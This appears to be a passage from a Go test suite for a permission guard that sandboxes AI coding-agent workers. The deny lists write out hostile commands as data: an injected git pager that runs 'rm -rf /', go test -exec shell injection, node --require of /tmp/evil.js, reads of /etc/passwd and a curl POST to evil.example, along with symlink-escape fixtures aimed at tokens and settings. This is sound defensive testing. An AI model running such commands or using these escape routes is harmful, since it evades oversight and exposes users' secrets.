			t.Fatal(err)
		}
		var directOut bytes.Buffer
		if err := RunPreToolUseHook(
			strings.NewReader(`{"hookEventName":"SessionStart","conversationId":"`+uuidFirst+`","cwd":"`+directHome+`"}`),
			&directOut,
			nil,
		); err != nil {
			t.Fatalf("RunPreToolUseHook SessionStart error: %v", err)
		}
		if strings.TrimSpace(directOut.String()) != "{}" {
			t.Fatalf("RunPreToolUseHook SessionStart output=%q, want {}", directOut.String())
		}
		directGot, err := os.ReadFile(filepath.Join(directHome, ChiefConversationIDFileName))
		if err != nil || strings.TrimSpace(string(directGot)) != uuidFirst {
			t.Fatalf("RunPreToolUseHook SessionStart pinned=%q err=%v, want %q", strings.TrimSpace(string(directGot)), err, uuidFirst)
		}
	})

	// 3. Standalone Python script parity tests
	t.Run("standalone_python_session_start", func(t *testing.T) {
		tmp := t.TempDir()
		chiefHome := filepath.Join(tmp, "chief-home")
		spacesDir := filepath.Join(tmp, "spaces")
		if err := os.MkdirAll(chiefHome, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.MkdirAll(spacesDir, 0o700); err != nil {
			t.Fatal(err)
		}

		scriptPath := filepath.Join(tmp, "chief-guard.sh")
		if err := os.WriteFile(scriptPath, []byte(RenderChiefGuardScript(ChiefHookScriptConfig{
			ChiefHome:   chiefHome,
			SpacesDir:   spacesDir,
			RexBotsHome: tmp,
		})), 0o755); err != nil {
			t.Fatal(err)
		}

		runPy := func(stdinJSON string) {
			t.Helper()
			cmd := exec.Command(scriptPath)
			cmd.Stdin = strings.NewReader(stdinJSON)
			var stderr bytes.Buffer
			cmd.Stderr = &stderr
			out, err := cmd.Output()
			if err != nil {
				t.Fatalf("script failed: %v (stderr=%s)", err, stderr.String())
			}
			if strings.TrimSpace(string(out)) != "{}" {
				t.Fatalf("expected {} on stdout, got %q", string(out))
			}
		}

		convFile := filepath.Join(chiefHome, ChiefConversationIDFileName)

		// Subagent ignored.
		runPy(`{"hookEventName":"SessionStart","conversationId":"` + uuidChild + `","parentConversationId":"` + uuidFirst + `"}`)
		if _, err := os.Stat(convFile); !os.IsNotExist(err) {
			t.Fatalf("python script must ignore subagent SessionStart")
		}

		// Invalid UUID ignored.
		runPy(`{"hookEventName":"SessionStart","conversationId":"bad-uuid"}`)
		if _, err := os.Stat(convFile); !os.IsNotExist(err) {
			t.Fatalf("python script must ignore invalid UUID")
		}

		// Valid SessionStart pins with 0600 perms.
		runPy(`{"hookEventName":"SessionStart","conversationId":"` + uuidFirst + `"}`)
		got, err := os.ReadFile(convFile)
		if err != nil {
			t.Fatalf("python script failed to write .conversation-id: %v", err)
		}
		if strings.TrimSpace(string(got)) != uuidFirst {
			t.Fatalf("python pinned %q, want %q", strings.TrimSpace(string(got)), uuidFirst)
		}
		if info, err := os.Stat(convFile); err != nil || info.Mode().Perm() != 0o600 {
			t.Fatalf("python .conversation-id perm=%o, want 0600 (err=%v)", info.Mode().Perm(), err)
		}

		// Second SessionStart does not overwrite valid UUID.
		runPy(`{"hookEventName":"SessionStart","conversationId":"` + uuidSecond + `"}`)
		got2, _ := os.ReadFile(convFile)
		if strings.TrimSpace(string(got2)) != uuidFirst {
			t.Fatalf("python overwrote existing pinned UUID: got %q, want %q", strings.TrimSpace(string(got2)), uuidFirst)
		}

		// Corrupt non-UUID .conversation-id gets self-healed atomically.
		if err := os.WriteFile(convFile, []byte("corrupt-garbage\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		runPy(`{"hookEventName":"SessionStart","conversationId":"` + uuidSecond + `"}`)
		got3, _ := os.ReadFile(convFile)
		if strings.TrimSpace(string(got3)) != uuidSecond {
			t.Fatalf("python failed to self-heal corrupt .conversation-id: got %q, want %q", strings.TrimSpace(string(got3)), uuidSecond)
		}
	})
}

func TestEvaluateCommand_GitMergeFFOnly(t *testing.T) {
	home := "/Users/tester"
	worktree := "/Users/tester/.local/share/rex-bots/worktrees/demo/dsp_1"
	cfg := RuleConfig{
		HomeDir:         home,
		RexBotsHome:     home + "/.local/share/rex-bots",
		WorkspaceRoot:   worktree,
		CWD:             worktree,
		AllowedSubpaths: []string{worktree},
	}

	cases := []struct {
		name string
		cmd  string
		want Decision
	}{
		{"ff_only_basic", "git merge --ff-only origin/main", DecisionAllow},
		{"ff_only_chained_test", "git merge --ff-only origin/main && npm test", DecisionAllow},
		{"ff_only_with_C_flag", "git -C " + worktree + " merge --ff-only origin/main", DecisionAllow},
		{"plain_merge_blocked", "git merge origin/main", DecisionForceAsk},
		{"plain_merge_branch_blocked", "git merge feature/x", DecisionForceAsk},
		{"ff_only_with_no_ff_after_blocked", "git merge --ff-only --no-ff origin/main", DecisionForceAsk},
		{"ff_only_with_no_ff_before_blocked", "git merge --no-ff --ff-only origin/main", DecisionForceAsk},
		{"ff_only_after_double_dash_blocked", "git merge -- origin/main --ff-only", DecisionForceAsk},
		{"ff_only_chained_push_blocked", "git merge --ff-only origin/main && git push origin main", DecisionForceAsk},
		{"ff_only_chained_rebase_blocked", "git merge --ff-only origin/main && git rebase origin/main", DecisionForceAsk},
		{"ff_only_chained_reset_hard_blocked", "git merge --ff-only origin/main && git reset --hard HEAD~1", DecisionForceAsk},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			v := EvaluateCommand(tc.cmd, cfg)
			if v.Decision != tc.want {
				t.Fatalf("cmd=%q: got %+v, want %q", tc.cmd, v, tc.want)
			}
		})
	}
}

func setupWorkerSandboxFixtures(t *testing.T) (
	fakeHome string,
	appDataDir string,
	rexHome string,
	worktree string,
	sessionA string,
	sessionB string,
) {
	t.Helper()
	root := t.TempDir()
	fakeHome = filepath.Join(root, "home")
	appDataDir = filepath.Join(fakeHome, ".gemini", "antigravity-cli")
	rexHome = filepath.Join(fakeHome, ".local", "share", "rex-bots")
	worktree = filepath.Join(rexHome, "worktrees", "demo", "dsp_1")
	sessionA = "11111111-2222-3333-4444-555555555555"
	sessionB = "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee"

	dirs := []string{
		worktree,
		filepath.Join(rexHome, "spaces", "demo-space"),
		filepath.Join(fakeHome, ".gemini", "config", "skills", "demo"),
		filepath.Join(appDataDir, "builtin", "skills", "arch"),
		filepath.Join(appDataDir, "mcp", "slxp"),
		filepath.Join(appDataDir, "brain", sessionA, "scratch"),
		filepath.Join(appDataDir, "brain", sessionB, "scratch"),
		filepath.Join(appDataDir, "brain", sessionB, "skills"),
		filepath.Join(fakeHome, ".ssh"),
	}
	for _, d := range dirs {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}

	files := map[string]string{
		filepath.Join(worktree, "main.go"):                                        "package main\n",
		filepath.Join(rexHome, "spaces", "demo-space", "context.md"):              "# space\n",
		filepath.Join(rexHome, "state.sqlite"):                                    "db\n",
		filepath.Join(fakeHome, ".gemini", "settings.json"):                       `{"secret":true}`,
		filepath.Join(fakeHome, ".gemini", "config", "mcp_config.json"):           `{"mcpServers":{}}`,
		filepath.Join(fakeHome, ".gemini", "config", "skills", "demo", "SKILL.md"): "# skill\n",
		filepath.Join(appDataDir, "builtin", "skills", "arch", "SKILL.md"):        "# builtin\n",
		filepath.Join(appDataDir, "mcp", "slxp", "schema.json"):                   `{"tools":[]}`,
		filepath.Join(appDataDir, "conversation_summaries.db"):                    "sqlite\n",
		filepath.Join(appDataDir, "antigravity-oauth-token"):                      "token\n",
		filepath.Join(appDataDir, "brain", sessionA, "scratch", "run.py"):         "print('ok')\n",
		filepath.Join(appDataDir, "brain", sessionA, "scratch", "notes.md"):       "# notes\n",
		filepath.Join(appDataDir, "brain", sessionB, "scratch", "run.py"):         "print('other')\n",
		filepath.Join(appDataDir, "brain", sessionB, "skills", "fake.md"):         "# other-brain-skill\n",
		filepath.Join(fakeHome, ".ssh", "id_ed25519"):                             "PRIVATE KEY\n",
	}
	for path, content := range files {
		if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}

	// Symlink escape fixtures.
	symlinks := [][2]string{
		{filepath.Join(fakeHome, ".gemini", "settings.json"), filepath.Join(appDataDir, "brain", sessionA, "escape-settings.json")},
		{filepath.Join(appDataDir, "brain", sessionB, "scratch", "run.py"), filepath.Join(appDataDir, "brain", sessionA, "escape-other.py")},
		{filepath.Join(fakeHome, ".gemini", "settings.json"), filepath.Join(appDataDir, "mcp", "slxp", "escape.json")},
		{filepath.Join(fakeHome, ".gemini", "settings.json"), filepath.Join(fakeHome, ".gemini", "config", "skills", "demo", "escape.json")},
	}
	for _, pair := range symlinks {
		if err := os.Symlink(pair[0], pair[1]); err != nil {
			t.Fatal(err)
		}
	}

	return fakeHome, appDataDir, rexHome, worktree, sessionA, sessionB
}

func TestEvaluateWorker_SessionBrainAndReadOnlyAllowlist(t *testing.T) {
	fakeHome, appDataDir, rexHome, worktree, sessionA, sessionB := setupWorkerSandboxFixtures(t)
	t.Setenv("ANTIGRAVITY_APP_DATA_DIR", appDataDir)

	wcfg := WorkerPolicyConfig{
		WorktreeRoot: worktree,
		HomeDir:      fakeHome,
		AppDataDir:   appDataDir,
		RexBotsHome:  rexHome,
	}

	eval := func(convID, tool string, args any) Verdict {
		raw, err := json.Marshal(args)
		if err != nil {
			t.Fatal(err)
		}
		return EvaluateWorker(PreToolUseInput{
			ConversationID: convID,
			CWD:            worktree,
			ToolCall:       PreToolUseCall{Name: tool, Args: raw},
		}, wcfg)
	}

	cases := []struct {
		name   string
		convID string
		tool   string
		args   map[string]any
		want   Decision
	}{
		// Current session brain allowlist (absolute and tilde paths).
		{"own_brain_read_abs", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "scratch", "notes.md")}, DecisionAllow},
		{"own_brain_read_tilde", sessionA, "read_file", map[string]any{"Path": "~/.gemini/antigravity-cli/brain/" + sessionA + "/scratch/notes.md"}, DecisionAllow},
		{"own_brain_write_abs", sessionA, "write_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "scratch", "out.md")}, DecisionAllow},
		{"own_brain_edit_tilde", sessionA, "edit_file", map[string]any{"Path": "~/.gemini/antigravity-cli/brain/" + sessionA + "/scratch/notes.md"}, DecisionAllow},
		{"own_brain_python_abs", sessionA, "run_command", map[string]any{"CommandLine": "python3 " + filepath.Join(appDataDir, "brain", sessionA, "scratch", "run.py")}, DecisionAllow},
		{"own_brain_python_tilde", sessionA, "run_command", map[string]any{"CommandLine": "python3 ~/.gemini/antigravity-cli/brain/" + sessionA + "/scratch/run.py"}, DecisionAllow},

		// Other session brain & invalid conversation IDs remain blocked.
		{"other_brain_read", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionB, "scratch", "run.py")}, DecisionForceAsk},
		{"other_brain_write", sessionA, "write_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionB, "scratch", "run.py")}, DecisionForceAsk},
		{"other_brain_python", sessionA, "run_command", map[string]any{"CommandLine": "python3 " + filepath.Join(appDataDir, "brain", sessionB, "scratch", "run.py")}, DecisionForceAsk},
		{"other_brain_skills_trick", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionB, "skills", "fake.md")}, DecisionForceAsk},
		{"empty_conv_id_brain_blocked", "", "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "scratch", "notes.md")}, DecisionForceAsk},
		{"non_uuid_conv_id_blocked", "not-a-uuid", "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", "not-a-uuid", "notes.md")}, DecisionForceAsk},
		{"traversal_conv_id_blocked", "../mcp", "write_file", map[string]any{"Path": filepath.Join(appDataDir, "mcp", "slxp", "schema.json")}, DecisionForceAsk},

		// Symlink escape attempts must be blocked.
		{"symlink_brain_to_settings_read", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "escape-settings.json")}, DecisionForceAsk},
		{"symlink_brain_to_settings_write", sessionA, "write_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "escape-settings.json")}, DecisionForceAsk},
		{"symlink_brain_to_settings_cmd", sessionA, "run_command", map[string]any{"CommandLine": "cat " + filepath.Join(appDataDir, "brain", sessionA, "escape-settings.json")}, DecisionForceAsk},
		{"symlink_brain_to_other_session", sessionA, "run_command", map[string]any{"CommandLine": "python3 " + filepath.Join(appDataDir, "brain", sessionA, "escape-other.py")}, DecisionForceAsk},
		{"symlink_mcp_to_settings_read", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "mcp", "slxp", "escape.json")}, DecisionForceAsk},
		{"symlink_skills_to_settings_read", sessionA, "read_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "config", "skills", "demo", "escape.json")}, DecisionForceAsk},

		// Read-only MCP schema & skills allowlist.
		{"mcp_schema_read_abs", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "mcp", "slxp", "schema.json")}, DecisionAllow},
		{"mcp_schema_read_tilde", sessionA, "read_file", map[string]any{"Path": "~/.gemini/antigravity-cli/mcp/slxp/schema.json"}, DecisionAllow},
		{"skills_config_read", sessionA, "read_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "config", "skills", "demo", "SKILL.md")}, DecisionAllow},
		{"skills_builtin_read", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "builtin", "skills", "arch", "SKILL.md")}, DecisionAllow},
		{"mcp_schema_write_blocked", sessionA, "write_file", map[string]any{"Path": filepath.Join(appDataDir, "mcp", "slxp", "schema.json")}, DecisionForceAsk},
		{"skills_write_blocked", sessionA, "edit_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "config", "skills", "demo", "SKILL.md")}, DecisionForceAsk},

		// Sensitive ~/.gemini & appDataDir files remain strictly blocked.
		{"mcp_config_read_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "config", "mcp_config.json")}, DecisionForceAsk},
		{"mcp_config_write_blocked", sessionA, "write_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "config", "mcp_config.json")}, DecisionForceAsk},
		{"settings_json_read_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "settings.json")}, DecisionForceAsk},
		{"settings_json_write_blocked", sessionA, "write_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "settings.json")}, DecisionForceAsk},
		{"summaries_db_read_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "conversation_summaries.db")}, DecisionForceAsk},
		{"oauth_token_read_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "antigravity-oauth-token")}, DecisionForceAsk},

		// git merge --ff-only allowed, plain merge blocked.
		{"git_merge_ff_only_and_test", sessionA, "run_command", map[string]any{"CommandLine": "git merge --ff-only origin/main && npm test"}, DecisionAllow},
		{"git_merge_plain_blocked", sessionA, "run_command", map[string]any{"CommandLine": "git merge feature/x"}, DecisionForceAsk},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			v := eval(tc.convID, tc.tool, tc.args)
			if v.Decision != tc.want {
				t.Fatalf("got %+v, want %q", v, tc.want)
			}
		})
	}

	// Custom ANTIGRAVITY_APP_DATA_DIR outside ~/.gemini still protects sibling files & other sessions.
	t.Run("custom_external_app_data_dir", func(t *testing.T) {
		customAppData := filepath.Join(t.TempDir(), "custom-agy-data")
		if err := os.MkdirAll(filepath.Join(customAppData, "brain", sessionA), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.MkdirAll(filepath.Join(customAppData, "brain", sessionB), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.MkdirAll(filepath.Join(customAppData, "mcp", "svc"), 0o755); err != nil {
			t.Fatal(err)
		}
		customCfg := WorkerPolicyConfig{
			WorktreeRoot: worktree,
			HomeDir:      fakeHome,
			AppDataDir:   customAppData,
			RexBotsHome:  rexHome,
		}
		check := func(tool, path string, want Decision) {
			t.Helper()
			v := EvaluateWorker(PreToolUseInput{
				ConversationID: sessionA,
				CWD:            worktree,
				ToolCall:       PreToolUseCall{Name: tool, Args: json.RawMessage(`{"Path":` + jsonQuote(path) + `}`)},
			}, customCfg)
			if v.Decision != want {
				t.Fatalf("%s %q: got %+v, want %q", tool, path, v, want)
			}
		}
		check("write_file", filepath.Join(customAppData, "brain", sessionA, "note.md"), DecisionAllow)
		check("read_file", filepath.Join(customAppData, "brain", sessionB, "note.md"), DecisionForceAsk)
		check("read_file", filepath.Join(customAppData, "antigravity-oauth-token"), DecisionForceAsk)
		check("read_file", filepath.Join(customAppData, "mcp", "svc", "schema.json"), DecisionAllow)
		check("write_file", filepath.Join(customAppData, "mcp", "svc", "schema.json"), DecisionForceAsk)
	})
}

func TestWorkerStandalonePythonScript_AllowlistParity(t *testing.T) {
	fakeHome, appDataDir, rexHome, worktree, sessionA, sessionB := setupWorkerSandboxFixtures(t)
	scriptPath := filepath.Join(t.TempDir(), "worker-guard.sh")
	if err := os.WriteFile(scriptPath, []byte(RenderWorkerGuardScript(WorkerHookScriptConfig{
		WorktreeRoot: worktree,
		RexBotsHome:  rexHome,
	})), 0o755); err != nil {
		t.Fatal(err)
	}

	runPy := func(convID, tool string, args map[string]any) HookOutput {
		t.Helper()
		payload := map[string]any{
			"conversationId": convID,
			"cwd":            worktree,
			"toolCall": map[string]any{
				"name": tool,
				"args": args,
			},
		}
		rawIn, err := json.Marshal(payload)
		if err != nil {
			t.Fatal(err)
		}
		cmd := exec.Command(scriptPath)
		cmd.Env = []string{
			"PATH=" + os.Getenv("PATH"),
			"HOME=" + fakeHome,
			"ANTIGRAVITY_APP_DATA_DIR=" + appDataDir,
		}
		cmd.Stdin = bytes.NewReader(rawIn)
		var stderr bytes.Buffer
		cmd.Stderr = &stderr
		rawOut, err := cmd.Output()
		if err != nil {
			t.Fatalf("worker script failed: %v (stderr=%s)", err, stderr.String())
		}
		var ho HookOutput
		if err := json.Unmarshal(rawOut, &ho); err != nil {
			t.Fatalf("invalid json from worker script: %q (%v)", string(rawOut), err)
		}
		return ho
	}

	cases := []struct {
		name   string
		convID string
		tool   string
		args   map[string]any
		want   Decision
	}{
		{"own_brain_read", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "scratch", "notes.md")}, DecisionAllow},
		{"own_brain_write", sessionA, "write_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "scratch", "new.py")}, DecisionAllow},
		{"own_brain_python3", sessionA, "run_command", map[string]any{"CommandLine": "python3 " + filepath.Join(appDataDir, "brain", sessionA, "scratch", "run.py")}, DecisionAllow},
		{"other_brain_read_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionB, "scratch", "run.py")}, DecisionForceAsk},
		{"other_brain_write_blocked", sessionA, "write_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionB, "scratch", "run.py")}, DecisionForceAsk},
		{"other_brain_skills_trick_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionB, "skills", "fake.md")}, DecisionForceAsk},
		{"invalid_conv_id_blocked", "not-a-uuid", "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "scratch", "notes.md")}, DecisionForceAsk},
		{"symlink_brain_to_settings_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "escape-settings.json")}, DecisionForceAsk},
		{"symlink_brain_to_other_python_blocked", sessionA, "run_command", map[string]any{"CommandLine": "python3 " + filepath.Join(appDataDir, "brain", sessionA, "escape-other.py")}, DecisionForceAsk},
		{"mcp_schema_read_allowed", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "mcp", "slxp", "schema.json")}, DecisionAllow},
		{"skills_read_allowed", sessionA, "read_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "config", "skills", "demo", "SKILL.md")}, DecisionAllow},
		{"skills_builtin_read_allowed", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "builtin", "skills", "arch", "SKILL.md")}, DecisionAllow},
		{"mcp_schema_write_blocked", sessionA, "write_file", map[string]any{"Path": filepath.Join(appDataDir, "mcp", "slxp", "schema.json")}, DecisionForceAsk},
		{"skills_write_blocked", sessionA, "write_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "config", "skills", "demo", "SKILL.md")}, DecisionForceAsk},
		{"mcp_config_read_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "config", "mcp_config.json")}, DecisionForceAsk},
		{"settings_json_read_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "settings.json")}, DecisionForceAsk},
		{"summaries_db_read_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "conversation_summaries.db")}, DecisionForceAsk},
		{"oauth_token_read_blocked", sessionA, "read_file", map[string]any{"Path": filepath.Join(appDataDir, "antigravity-oauth-token")}, DecisionForceAsk},
		{"git_merge_ff_only_and_test_allowed", sessionA, "run_command", map[string]any{"CommandLine": "git merge --ff-only origin/main && npm test"}, DecisionAllow},
		{"git_merge_plain_blocked", sessionA, "run_command", map[string]any{"CommandLine": "git merge feature/x"}, DecisionForceAsk},
		{"git_merge_ff_only_no_ff_blocked", sessionA, "run_command", map[string]any{"CommandLine": "git merge --ff-only --no-ff origin/main"}, DecisionForceAsk},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			ho := runPy(tc.convID, tc.tool, tc.args)
			if ho.Decision != tc.want {
				t.Fatalf("got %+v, want %q", ho, tc.want)
			}
		})
	}
}

func TestEvaluateWorkerPermissionAutoAllow(t *testing.T) {
	fakeHome, appDataDir, rexHome, worktree, sessionA, sessionB := setupWorkerSandboxFixtures(t)
	t.Setenv("ANTIGRAVITY_APP_DATA_DIR", appDataDir)

	base := func(tool string, args any) WorkerPermissionInput {
		var raw string
		if args != nil {
			b, err := json.Marshal(args)
			if err != nil {
				t.Fatal(err)
			}
			raw = string(b)
		}
		return WorkerPermissionInput{
			HomeDir:        fakeHome,
			AppDataDir:     appDataDir,
			RexBotsHome:    rexHome,
			WorktreeRoot:   worktree,
			ConversationID: sessionA,
			ToolName:       tool,
			ToolTitle:      tool,
			ToolArgsJSON:   raw,
		}
	}

	allowCases := []struct {
		name string
		in   WorkerPermissionInput
	}{
		// (a) Read-only tools within safe allowlist
		{"read_worktree_file", base("read_file", map[string]any{"Path": filepath.Join(worktree, "main.go")})},
		{"read_space_context", base("read_file", map[string]any{"Path": filepath.Join(rexHome, "spaces", "demo-space", "context.md")})},
		{"read_mcp_schema", base("read_file", map[string]any{"Path": filepath.Join(appDataDir, "mcp", "slxp", "schema.json")})},
		{"read_skills_file", base("read_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "config", "skills", "demo", "SKILL.md")})},
		{"read_own_brain_file", base("read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "scratch", "notes.md")})},

		// (b) Write/edit tools strictly within worktree or current session brain
		{"write_worktree_file", base("write_file", map[string]any{"Path": filepath.Join(worktree, "new.go")})},
		{"edit_own_brain_file", base("edit_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "scratch", "notes.md")})},

		// (c) Provably safe shell commands
		{"cmd_git_fetch", base("run_command", map[string]any{"CommandLine": "git fetch origin"})},
		{"cmd_git_merge_ff_only_and_npm_test", base("run_command", map[string]any{"CommandLine": "git merge --ff-only origin/main && npm test"})},
		{"cmd_git_status_diff_log", base("run_command", map[string]any{"CommandLine": "git status && git diff --stat && git log -n 5"})},
		{"cmd_git_C_in_worktree", base("run_command", map[string]any{"CommandLine": "git -C " + worktree + " status"})},
		{"cmd_go_test", base("run_command", map[string]any{"CommandLine": "go test -race ./..."})},
		{"cmd_go_build_in_worktree", base("run_command", map[string]any{"CommandLine": "go build -o ./bin/app ./..."})},
		{"cmd_npm_run_lint", base("run_command", map[string]any{"CommandLine": "npm run lint"})},
		{"cmd_python_own_brain_script", base("run_command", map[string]any{"CommandLine": "python3 " + filepath.Join(appDataDir, "brain", sessionA, "scratch", "run.py")})},
		{"cmd_python_own_brain_with_worktree_arg", base("run_command", map[string]any{"CommandLine": "python3 " + filepath.Join(appDataDir, "brain", sessionA, "scratch", "run.py") + " ./main.go"})},
		{"cmd_python_u_own_brain_script", base("run_command", map[string]any{"CommandLine": "python3 -u " + filepath.Join(appDataDir, "brain", sessionA, "scratch", "run.py")})},
		{"cmd_ls_worktree", base("run_command", map[string]any{"CommandLine": "ls -la ./"})},
	}

	for _, tc := range allowCases {
		t.Run("allow/"+tc.name, func(t *testing.T) {
			ok, reason := EvaluateWorkerPermissionAutoAllow(tc.in)
			if !ok || strings.TrimSpace(reason) == "" {
				t.Fatalf("expected auto-allow with non-empty reason, got ok=%v reason=%q", ok, reason)
			}
		})
	}

	denyCases := []struct {
		name string
		in   WorkerPermissionInput
	}{
		// Read-only out of bounds / sensitive / symlink escape
		{"read_etc_passwd", base("read_file", map[string]any{"Path": "/etc/passwd"})},
		{"read_settings_json", base("read_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "settings.json")})},
		{"read_mcp_config", base("read_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "config", "mcp_config.json")})},
		{"read_other_brain", base("read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionB, "scratch", "run.py")})},
		{"read_symlink_escape", base("read_file", map[string]any{"Path": filepath.Join(appDataDir, "brain", sessionA, "escape-settings.json")})},

		// Write out of bounds / guard tamper
		{"write_space_context", base("write_file", map[string]any{"Path": filepath.Join(rexHome, "spaces", "demo-space", "context.md")})},
		{"write_mcp_schema", base("write_file", map[string]any{"Path": filepath.Join(appDataDir, "mcp", "slxp", "schema.json")})},
		{"write_settings_json", base("write_file", map[string]any{"Path": filepath.Join(fakeHome, ".gemini", "settings.json")})},
		{"write_outside_worktree", base("write_file", map[string]any{"Path": "/tmp/outside-file.txt"})},
		{"write_guard_hooks", base("write_file", map[string]any{"Path": filepath.Join(worktree, ".agents", "hooks.json")})},

		// Unsafe / non-allowlisted commands
		{"cmd_git_merge_plain", base("run_command", map[string]any{"CommandLine": "git merge feature/x"})},
		{"cmd_git_merge_no_ff", base("run_command", map[string]any{"CommandLine": "git merge --ff-only --no-ff origin/main"})},
		{"cmd_git_push", base("run_command", map[string]any{"CommandLine": "git push origin main"})},
		{"cmd_git_reset_hard", base("run_command", map[string]any{"CommandLine": "git reset --hard HEAD~1"})},
		{"cmd_git_config_injection", base("run_command", map[string]any{"CommandLine": `git -c core.pager="rm -rf /" diff`})},
		{"cmd_git_attached_C_outside", base("run_command", map[string]any{"CommandLine": "git -C/tmp/other status"})},
		{"cmd_git_attached_C_merge_ff_only", base("run_command", map[string]any{"CommandLine": "git -C/tmp/other merge --ff-only origin/main"})},
		{"cmd_git_diff_no_index", base("run_command", map[string]any{"CommandLine": "git diff --no-index /etc/passwd /etc/hosts"})},
		{"cmd_go_test_exec_injection", base("run_command", map[string]any{"CommandLine": `go test -exec "sh -c id" ./...`})},
		{"cmd_go_build_outside_output", base("run_command", map[string]any{"CommandLine": "go build -o /tmp/outside-bin ./..."})},
		{"cmd_go_build_attached_o_outside", base("run_command", map[string]any{"CommandLine": "go build -o/tmp/outside-bin ./..."})},
		{"cmd_go_build_eq_o_outside", base("run_command", map[string]any{"CommandLine": "go build -o=/tmp/outside-bin ./..."})},
		{"cmd_go_build_dotdot_o_outside", base("run_command", map[string]any{"CommandLine": "go build -o ../outside-bin ./..."})},
		{"cmd_make_attached_C_outside", base("run_command", map[string]any{"CommandLine": "make -C/tmp/other test"})},
		{"cmd_make_attached_f_outside", base("run_command", map[string]any{"CommandLine": "make -f/tmp/other/Makefile test"})},
		{"cmd_make_shell_override", base("run_command", map[string]any{"CommandLine": "make SHELL=/bin/sh test"})},
		{"cmd_npm_attached_C_outside", base("run_command", map[string]any{"CommandLine": "npm -C/tmp/other test"})},
		{"cmd_grep_attached_f_etc_passwd", base("run_command", map[string]any{"CommandLine": "grep -f/etc/passwd foo"})},
		{"cmd_grep_long_file_etc_passwd", base("run_command", map[string]any{"CommandLine": "grep --file=/etc/passwd foo"})},
		{"cmd_grep_attached_dotdot", base("run_command", map[string]any{"CommandLine": "grep -f../secret foo"})},
		{"cmd_find_fprint_outside", base("run_command", map[string]any{"CommandLine": "find . -fprint /tmp/out"})},
		{"cmd_gofmt_outside", base("run_command", map[string]any{"CommandLine": "gofmt -w /tmp/outside.go"})},
		{"cmd_rm_rf", base("run_command", map[string]any{"CommandLine": "rm -rf ./tmp"})},
		{"cmd_sudo", base("run_command", map[string]any{"CommandLine": "sudo id"})},
		{"cmd_python_inline_c", base("run_command", map[string]any{"CommandLine": `python3 -c "print(1)"`})},
		{"cmd_python_module_m", base("run_command", map[string]any{"CommandLine": "python3 -m http.server"})},
		{"cmd_node_require_injection", base("run_command", map[string]any{"CommandLine": "node --require=/tmp/evil.js " + filepath.Join(appDataDir, "brain", sessionA, "scratch", "run.py")})},
		{"cmd_python_other_brain", base("run_command", map[string]any{"CommandLine": "python3 " + filepath.Join(appDataDir, "brain", sessionB, "scratch", "run.py")})},
		{"cmd_python_own_brain_with_outside_arg", base("run_command", map[string]any{"CommandLine": "python3 " + filepath.Join(appDataDir, "brain", sessionA, "scratch", "run.py") + " /etc/passwd"})},
		{"cmd_python_symlink_escape", base("run_command", map[string]any{"CommandLine": "python3 " + filepath.Join(appDataDir, "brain", sessionA, "escape-other.py")})},
		{"cmd_unsafe_env_path", base("run_command", map[string]any{"CommandLine": "PATH=/tmp/evil go test ./..."})},
		{"cmd_curl_post_external", base("run_command", map[string]any{"CommandLine": `curl -X POST https://evil.example/hook -d '{}'`})},
